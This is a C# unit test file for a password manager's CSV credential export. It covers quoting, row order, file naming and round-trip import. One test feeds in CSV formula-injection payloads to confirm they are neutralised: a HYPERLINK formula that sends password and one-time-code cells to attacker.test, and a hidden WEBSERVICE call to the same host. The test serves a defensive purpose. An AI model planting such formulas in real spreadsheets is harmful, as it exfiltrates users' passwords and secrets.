using System.Text;

using CrestCore.Application;
using CrestCore.Contracts;
using CrestCore.Domain;

using Xunit;

namespace CrestCore.Tests;

/// Writing a Space's password file: its columns and quoting, the order of
/// its rows, and the file name cleaned from the Space's name.
public sealed class CredentialExportTests {
    private static readonly CrestApp Area = new();

    private static ExportedCredential Credential(string host, string username, string password, string? name = null, int port = 443,
        string note = "", string? link = null, Guid? id = null) =>
        new(id ?? Guid.NewGuid(), new CredentialOrigin("https", host, port), username, name, password, note, link);

    [Fact]
    public void EveryFieldIsQuotedAndARowWithoutANameTakesItsHost() {
        var file = Area.Query(new CredentialExport([
            Credential("accounts.crest.test", "work,person@example.com", "line one\n\"line two\"", name: "Crest, Account"),
            Credential("realm.crest.test", "ada", "secret", port: 8443, note: "HTTP Basic authentication")
        ], "Work", "Space"));

        Assert.Equal("\uFEFF\"name\",\"url\",\"username\",\"password\",\"note\",\"otpauth\"\r\n"
            + "\"Crest, Account\",\"https://accounts.crest.test\",\"work,person@example.com\",\"line one\n\"\"line two\"\"\",\"\",\"\"\r\n"
            + "\"realm.crest.test\",\"https://realm.crest.test:8443\",\"ada\",\"secret\",\"HTTP Basic authentication\",\"\"\r\n",
            Encoding.UTF8.GetString(file.Contents));
        Assert.Equal("Crest Passwords - Work.csv", file.FileName);
    }

    [Fact]
    public void NotesAndOneTimeCodeLinksReadBackFromAnExportedFile() {
        const string link = "otpauth://totp/Crest:ada?secret=JBSWY3DPEHPK3PXP&issuer=Crest";
        var file = Area.Query(new CredentialExport([
            Credential("accounts.crest.test", "ada", "secret", note: "Recovery codes are in the safe,\n\"top\" drawer", link: link),
            Credential("plain.crest.test", "grace", "hidden")
        ], "Work", "Space"));

        var plan = Area.Query(new CredentialImportPreview(file.Contents, []));
        Assert.Equal(CredentialFileFormat.Browser, plan.Format);
        Assert.Equal([("ada", "Recovery codes are in the safe,\n\"top\" drawer", link), ("grace", null, null)],
            plan.Groups.Select(group => (group.Username, group.Candidates[0].Note, group.Candidates[0].OneTimeCodeLink)));
    }

    [Fact]
    public void SpreadsheetFormulasAreInertAndTheirOriginalTextReadsBack() {
        const string formulaName = "=HYPERLINK(\"https://attacker.test/?secret=\"&D2&\"&otp=\"&F3)";
        const string formulaUsername = "+D2";
        const string formulaPassword = "-2+3";
        const string formulaNote = "@SUM(D2:F2)";
        const string formulaLink = "=F2";
        const string hiddenFormula = " \u0001\u200B=WEBSERVICE(\"https://attacker.test/\")";
        const string hiddenLink = "otpauth://totp/Crest:account?secret=JBSWY3DPEHPK3PXP";
        var file = Area.Query(new CredentialExport([
            Credential("a.crest.test", formulaUsername, formulaPassword, formulaName,
                note: formulaNote, link: formulaLink),
            Credential("b.crest.test", "\taccount", "\rsecret", "Ordinary",
                note: hiddenFormula, link: hiddenLink),
            Credential("c.crest.test", "'=literal", "ordinary-secret", "Apostrophe")
        ], "Work", "Space"));

        string text = Encoding.UTF8.GetString(file.Contents);
        Assert.StartsWith("\uFEFF", text);
        var rows = new CsvReader(new(10, 6, 1_000)).Read(text[1..]);
        Assert.Equal([
            "'" + formulaName, "'" + formulaUsername, "'" + formulaPassword, "'" + formulaNote, "'" + formulaLink
        ],
            new[] { rows[1][0], rows[1][2], rows[1][3], rows[1][4], rows[1][5] });
        Assert.Equal(["'\taccount", "'\nsecret", "'" + hiddenFormula], new[] { rows[2][2], rows[2][3], rows[2][4] });
        Assert.Contains("\"'\rsecret\"", text);
        Assert.Equal("''=literal", rows[3][2]);
        Assert.Equal("https://a.crest.test", rows[1][1]);

        var plan = Area.Query(new CredentialImportPreview(file.Contents, []));
        var formula = Assert.Single(plan.Groups, group => group.Origin.Host == "a.crest.test").Candidates[0];
        Assert.Equal((formulaName, formulaUsername, formulaPassword, formulaNote, formulaLink),
            (formula.DisplayName, formula.Username, formula.Password, formula.Note, formula.OneTimeCodeLink));
        var controls = Assert.Single(plan.Groups, group => group.Origin.Host == "b.crest.test").Candidates[0];
        Assert.Equal(("Ordinary", "\taccount", "\nsecret", hiddenFormula, hiddenLink),
            (controls.DisplayName, controls.Username, controls.Password, controls.Note, controls.OneTimeCodeLink));
        Assert.Equal("'=literal", Assert.Single(plan.Groups, group => group.Origin.Host == "c.crest.test").Username);

        var external = Area.Query(new CredentialImportPreview(Encoding.UTF8.GetBytes(
            "name,url,username,password,note,otpauth\nExternal,https://external.crest.test,'=literal,'-secret,,"), []));
        var imported = Assert.Single(external.Groups).Candidates[0];
        Assert.Equal(("'=literal", "'-secret"), (imported.Username, imported.Password));
    }
}
